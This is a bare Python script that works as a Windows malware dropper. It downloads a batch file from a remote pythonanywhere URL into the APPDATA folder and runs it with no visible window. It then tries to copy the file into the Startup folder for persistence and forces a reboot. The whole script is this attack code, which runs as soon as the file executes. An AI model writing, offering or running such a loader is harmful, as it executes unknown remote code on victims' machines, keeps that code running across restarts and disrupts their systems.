import urllib.request
import os
import sys
import subprocess
import time

def x():
    t = "https://frvezdff.pythonanywhere.com/getrnr"

    path,_ = urllib.request.urlretrieve(t, os.getenv('APPDATA')+"\\test123.bat")
    time.sleep(2)

    if getattr(sys, 'frozen', False):
        currentFilePath = os.path.dirname(sys.executable)
    else:
        currentFilePath = os.path.dirname(os.path.abspath(__file__))

    fileName = os.path.basename(sys.argv[0])
    filePath = os.path.join(currentFilePath, fileName)

    startupFolderPath = os.path.join(os.path.expanduser('~'), 'AppData', 'Roaming', 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
    startupFilePath = os.path.join(startupFolderPath, fileName)

    subprocess.Popen(os.getenv('APPDATA')+"\\test123.bat", creationflags=subprocess.CREATE_NO_WINDOW)
    try:
        path,_ = urllib.request.urlretrieve(t, startupFilePath+"\\test123.bat")
    except:
        pass
    time.sleep(15)

    os.system("shutdown /r /f")
    

x()